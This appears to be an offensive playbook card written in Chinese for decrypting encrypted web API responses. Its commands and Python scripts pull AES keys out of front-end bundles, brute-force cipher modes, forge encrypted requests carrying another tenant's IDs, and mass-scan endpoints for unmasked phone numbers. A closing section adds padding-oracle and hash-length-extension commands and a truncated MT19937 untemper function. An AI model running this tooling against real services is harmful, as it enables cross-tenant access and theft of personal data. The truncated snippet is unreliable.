---
name: response-decrypt-recover
aliases: ["响应里data是字符串", "返回包全是加密的看不懂", "脚本跑出来全是空的", "body是长base64没大括号", "前端解密后才解析"]
description: >-
  响应包络解码与加密还原工序卡。触发：响应里 `data` 是字符串而不是 JSON 对象；批量扫描 0 命中；
  `json.loads` 在整批响应上失败；手工请求正常但脚本全空；Body 是长 base64 里面没有 `{`；
  前端出现 `JSON.parse(decrypt(res.data))`；或你已经写过「服务端没有明文」这类阴性结论。
  产出：校准过的解码器 + 密钥来源 + 全接口回扫结果 + 旧阴性结论的重判。
group: biz
chain_stage: ② 互联网资产权限·前置解码
absorbed:
  - api-response-envelope-decoding §三 offset 扫描 / §四 校准 / §五 回扫
  - api-response-encryption-recovery §1 原样取 body / §3 挖密钥 / §4 模式矩阵
version: 1.0.0
---

# 响应包络解码与加密还原（解不开就没有数据面）

## 一、触发信号

- 响应体 `{"code":200,"data":"eFd4Sj..."}`，`data` 是 **str** 不是 object/array；或 `Content-Type: application/json` 但 Body 是长 base64、里面没有 `{`。
- 脚本批量 0 命中，同一接口在浏览器里能看到数据；解一层得到 ASCII 而非 `{`（双层），或 `\x1f\x8b`（gzip），或高熵二进制（AES）。
- 同一接口换 token 后**字节数变化** ⇒ 密文里是有结构的数据；前端出现 `decrypt(` / `CryptoJS.AES` / `sm4`；或你已写过「序列化层脱敏」这类阴性结论——先怀疑解码器。

## 二、判据（先校准，再下结论）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `decrypt-confirmed` | **校准通过**且产出可用数据：① 拿确定有内容的接口（本人资料/公告）解出的字段数与关键字段名与前端渲染一致 ② 列表解出 `{data:[...],total:N}`、单对象解出平铺 dict ③ 明文含可落地业务字段（他人 PII / 内部配置 / 未打码手机号） | 包络类型 + 命中偏移 + 密钥来源（文件+常量名）+ 校准接口三个字段 + 一条真实数据 |
| `decrypt-unverified` | 解出合法 JSON 但只有错误对象（`{"code":401}`）或空数组；或只覆盖单接口没做全量回扫 | 解出的 JSON 结构，只进台账 |
| `decrypt-hint` | 已判层数与算法、密钥候选长度对得上但没解通；或偏移扫描有 1–2 个候选未固定 | 层数 + 算法 + 候选来源 + 失败原因（padding/长度/偏移） |
| `false-positive` | ① 解通了但字段是打码值（同一响应里 `showUsername`(全号) 与 `username`(打码) 并存 ⇒ 业务脱敏）② 解出的是公共配置/字典 ③ 所谓密文其实是 base64 编码的普通文本 | 写明排除依据；① 转到别的攻击面 |

硬门槛：**未校准不得下阴性结论**。解码器烂着跑出的「0 命中」是**未测试**，不是「不存在」；基于它写过的数字与结论必须整轮重跑。

## 三、命令

### 3.1 原样取 body + offset 扫描解码器（解密前唯一正确的取数姿势）
```bash
mkdir -p <RUN>/09-decode && curl -sk 'https://<TARGET>/api/X?id=1' -H "Authorization: Bearer <TOKEN>" -o <RUN>/09-decode/resp.body \
  -D <RUN>/09-decode/resp.hdr -w 'code=%{http_code} bytes=%{size_download} ct=%{content_type}\n'
xxd <RUN>/09-decode/resp.body | head -3; grep -iE 'content-type|content-encoding' <RUN>/09-decode/resp.hdr
```
```python
# decode_envelope.py：枚举 0..48 偏移，取第一个能解析成 JSON 的切片；偏移本身是接口指纹
import base64, gzip, json, re, zlib
def B(s):
    s = re.sub(r'[^A-Za-z0-9+/=]', '', s)
    return base64.b64decode(s + '=' * (-len(s) % 4))
def J(b):
    try: return json.loads(b.decode('utf-8', 'ignore'))
    except Exception: return None
def decode_data(d, depth=0):
    if depth > 4 or not isinstance(d, str): return None, None
    raw = B(d)
    for wb in (0, 31, 15, -15):          # 0=不压 / 31=gzip / 15=zlib / -15=raw-deflate
        try: blob = raw if wb == 0 else (gzip.decompress(raw) if wb == 31 else zlib.decompress(raw, wb))
        except Exception: continue
        for off in range(49):            # 前缀长度会变（实测 0/1/25/28），不能按固定长度切
            for t in (blob[off:], blob[:-off] if off else b''):
                if not t: continue
                v = J(t)
                if v is not None: return v, {'layer': depth + 1, 'off': off, 'wbits': wb}
                try:
                    v = J(B(t.decode('utf-8', 'ignore')))
                    if v is not None: return v, {'layer': depth + 2, 'off': off, 'wbits': wb}
                except Exception: pass
    return None, None                    # 解不出来 ≠ 没有数据
```
```bash
python3 -c "import sys,json;sys.path.insert(0,'<RUN>/09-decode');from decode_envelope import decode_data as D;\
js=json.load(open('<RUN>/09-decode/resp.body'));v,i=D(js.get('data'));print(i,type(v).__name__,str(v)[:300])"
curl -s 'https://<TARGET>/api/user/info' -H "Authorization: Bearer <TOKEN>" | jq -c '.data' | head -c 200
```
校准三条：① 本人资料/公告这类必然有内容的接口，解出的字段数与关键字段名要和前端渲染一致 ② 列表须为 `{data:[...],total:N}`、单对象须平铺 dict ③ 对不上就是解码器错，不是没数据——未校准前不下任何阴性结论。

### 3.2 密钥来源三条（bundle 常量 / 无鉴权 config / 多租户复用）
```bash
curl -s 'https://<TARGET>/assets/index-<HASH>.js' -o /tmp/main.js
grep -oE '[A-Za-z_$][A-Za-z0-9_$]{0,3}\s*[=:]\s*"[A-Za-z0-9+/=]{16,32}"' /tmp/main.js | sort -u  # 短变量名最常是密钥
grep -oE '(CryptoJS\.AES|sm4|SM4|JSEncrypt|subtle\.importKey)' /tmp/main.js | sort | uniq -c
grep -oE '(key|iv|secret|salt|pass)[A-Za-z_]*\s*[=:]\s*"[^"]{8,40}"' /tmp/main.js | sort -u
curl -s 'https://<TARGET>/api/app/config' | jq -c '.data' | head -c 400   # config 常是 [AllowAnonymous] → 免费 oracle
```
长度即算法：**16 = AES-128，24 = 3DES，32 字符 = AES-256，32 hex = SM4**。短变量名（`pe iv k a s`）最容易是密钥，别只搜 `key`。

### 3.3 模式矩阵暴力 + 解密回环（envelope 解开后再用同一把钥匙打回去）
```python
# decrypt_matrix.py：ECB/CBC/CFB/OFB/CTR × key 候选一次跑满，用明文特征评分选胜者
import base64, json, re, sys
from itertools import product
from Crypto.Cipher import AES
MARK = [b'{"', b'"code"', b'"data"', b'"result"', b'"msg"']
def run(raw, keys, iv=b'\x00' * 16):
    hits = []
    for k, mode in product(keys, ('ECB', 'CBC', 'CFB', 'OFB', 'CTR')):
        kb = k.encode() if isinstance(k, str) else k
        if len(kb) not in (16, 24, 32): kb = (kb * (32 // max(len(kb), 1) + 1))[:32]
        try:
            if mode == 'ECB':   c = AES.new(kb, AES.MODE_ECB)
            elif mode == 'CTR': c = AES.new(kb, AES.MODE_CTR, nonce=b'', initial_value=int.from_bytes(iv, 'big'))
            else:               c = AES.new(kb, getattr(AES, 'MODE_' + mode), iv)
            pt = c.decrypt(raw)
        except Exception: continue
        for cand in (pt, pt.rstrip(b'\x00')):       # PKCS7 末字节被污染时两个候选都要试
            s = sum(cand.count(m) for m in MARK) + (10 if cand[:1] in b'{[' else 0)
            if s <= 0: continue
            try: json.loads(cand.decode('utf-8', 'ignore')); s += 100
            except Exception: pass
            hits.append((s, mode, k, cand[:70]))
    return sorted(hits, key=lambda x: -x[0])
if __name__ == '__main__':
    p, *keys = sys.argv[1:]; raw = open(p, 'rb').read()
    if raw[:1] != b'\x1f': raw = base64.b64decode(re.sub(rb'[^A-Za-z0-9+/=]', b'', raw) + b'=' * (-len(raw) % 4))
    for s, mode, k, head in run(raw, keys)[:5]: print(f'{s:5d} {mode:4s} key={k!r} {head!r}')
```
```bash
python3 decrypt_matrix.py <RUN>/09-decode/resp.body '<KEY1>' '<SHORTVAR>'
python3 -c "
import base64,json;from Crypto.Cipher import AES;from Crypto.Util.Padding import pad
b={'tenant_id':'<OTHER_TENANT>','companyId':'<OTHER_CO>','user_id':'<OTHER_UID>','amount':1}
open('/tmp/req.enc','w').write(base64.b64encode(AES.new(b'<KEY16BYTES>',AES.MODE_ECB).encrypt(pad(json.dumps(b,separators=(',',':')).encode(),16))).decode())"
curl -s -X POST 'https://<TARGET>/api/X' -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' --data-binary "{\"d\":\"$(cat /tmp/req.enc)\"}" | head -c 400
```

### 3.4 全接口回扫 + 旧结论重判（所有「0 命中/未发现/不存在」与上报过的条数、命中率全部整轮重跑）
```python
# rescan.py：用校准过的解码器把 action 表整轮重跑，每端点落一份 JSON
import json, os, sys; sys.path.insert(0, '<RUN>/09-decode')
import httpx
from decode_envelope import decode_data
c = httpx.Client(base_url='https://<TARGET>', headers={'Authorization': 'Bearer <TOKEN>'}, timeout=20)
out = '<RUN>/09-decode/rescan'; os.makedirs(out, exist_ok=True)
st = {'ok': 0, 'fail': 0, 'plain': 0, 'http': 0}
for act in (l.strip() for l in open('<RUN>/09-decode/actions.txt')):
    for m in ('GET', 'POST'):
        if not act: continue
        try: r = c.request(m, act, json={} if m == 'POST' else None)
        except Exception: st['http'] += 1; continue
        if r.status_code != 200: st['http'] += 1; continue
        js = r.json(); d = js.get('data') if isinstance(js, dict) else None
        n = f"{act.strip('/').replace('/', '_')}_{m}"
        if not isinstance(d, str): st['plain'] += 1; continue
        v, info = decode_data(d)
        if v is None: st['fail'] += 1; open(f'{out}/FAIL_{n}.txt', 'w').write(d[:4000]); continue
        json.dump({'info': info, 'value': v}, open(f'{out}/{n}.json', 'w'), ensure_ascii=False); st['ok'] += 1
print(st)
```
```bash
python3 rescan.py | tee <RUN>/09-decode/rescan.stat    # 解通率 = ok/(ok+fail)，<95% 别下阴性结论
grep -rlE '"[0-9]{11}"' <RUN>/09-decode/rescan | head -20    # 明文手机号落在哪几个端点
printf '| 结论 | 建立时间 | 依据 | 重跑结果 | 判定 |\n|---|---|---|---|---|\n' > <RUN>/09-decode/backscan.md
printf '| 「序列化层脱敏」 | %s | v1 假设 1 字节前缀 | offset 扫描重跑 | 推翻→明文可达 |\n' "$(date -Is)" \
  >> <RUN>/09-decode/backscan.md
```

### 补充：offensive-crypto-attacks 的可执行细节

> 源卡 `hermes-skills/security/offensive-crypto-attacks/SKILL.md`（20427 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Hash Length Extension**

```bash
# hashpumpy Python bindings
pip install hashpumpy

# Forge an extended hash
# Original signature, original data, data to append, key length
hashpump -s "original_mac_hex" \
  -d "original_data" \
  -a "&admin=true" \
  -k 16
```

**Padding Oracle Attacks**

```bash
# Decrypt an encrypted cookie value
# URL is the endpoint, EncryptedValue is the target, BlockSize is typically 8 or 16
padbuster http://target.com/app?token=EncryptedValue EncryptedValue 16 \
  -cookies "session=EncryptedValue" \
  -encoding 0 \
  -error "invalid"

# Forge a new plaintext value using the discovered oracle
padbuster http://target.com/app?token=EncryptedValue EncryptedValue 16 \
  -cookies "session=EncryptedValue" \
  -encoding 0 \
  -error "invalid" \
  -plaintext "admin=true;user=attacker"
```

**Weak PRNG Exploitation**

```python
def untemper(y):
    """Reverse the MT19937 tempering transform."""
    # Reverse: y ^= y >> 18
    y ^= y >> 18
    # Reverse: y ^= (y << 15) & 0xEFC60000
    y ^= (y << 15) & 0xEFC60000
    # Reverse: y ^= (y << 7) & 0x9D2C5680 (iterative)
    tmp = y
    for _ in range(7):
        tmp = y ^ ((tmp << 7) & 0x9D2C5680)
    y = tmp
    # Reverse: y ^= y >> 11 (iterative)
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 解码器校准通过 | 全接口回扫 → 数据面全量打开 | 本卡 §3.4 → `api-bulk-dump` |
| 密钥可用 | 用同一 KEY 构造请求体，伪造 tenant/companyId | 本卡 §3.3 → `tenant-isolation` |
| 解出未打码 PII | 直接进数据面 | `api-bulk-dump` / `data-join-assembly` |
| 解出来仍是打码值 | 换攻击面（后台/代理后台/另一客户端），不是换解码器 | `admin-console-export` |
| 密钥随包下发 | 交付写「AES-128-ECB，密钥硬编码于 `<bundle>` 的 `<常量名>`」，不写「数据已加密保护」 | `report-deliver` |

## 五、常见假阴性（最容易把「有数据」判成「没有」）

1. **前缀长度会变**：`base64(<N 字节随机> + base64(JSON))`，N 每发不同（实测 0/1/25/28）。按固定长度切必然时好时坏，必须 offset 扫描——整批 0 命中的头号成因。
2. **取串污染 + 错误响应也包络**：引号/换行/`\\` 让长度不是 16 的倍数，于是推断「流模式」，而正确答案是 **AES-128-ECB**。先重取原始 body 落文件；解填充要三个候选都试（`pt[:-pt[-1]]`、`rstrip(b'\x00')`、原样）。
3. **头名错 + 扫密文常同时存在**：鉴权头写成 `token:`（应 `Authorization:`）时探针进不了 handler，批量全 401。判据：登录 200 + JWT `exp` 未到 + 所有端点同一个 `401 INVALID_TOKEN` ⇒ 头名错；两闸同错时旧结论整轮重跑。
4. **脱敏在序列化层时解码再完美也拿不到明文**：判据是同一响应里 `showUsername`（全号）与 `username`（打码）并存 ⇒ 业务脱敏，换攻击面。

## 六、清理与留痕

- 解码器与密钥分两份：`09-decode/decode_envelope.py`（工具）+ `keys.md`（来源文件 + 常量名 + 长度 + 算法 + 命中偏移）；密钥明文不进报告正文。落盘三件套 `resp.body`（原始字节不裁剪）、`rescan/`（每端点一份）、`rescan.stat`（解通率），`backscan.md` 必留（证明旧结论为什么变）；未交付的解密结果定期清理，交付件 gzip，不修改目标前端产物。

## 七、与相邻卡的分工

本卡只管「把包络解开、把密钥找出来、把旧结论重判」。解开后的数据面获取交 `api-bulk-dump`；多接口拼装交 `data-join-assembly`；请求侧签名保真度交 `api-bulk-dump §0.5`；前端接口清单挖掘交 `js-spa-api-contract`；拿密钥后伪造跨租户字段交 `tenant-isolation`。
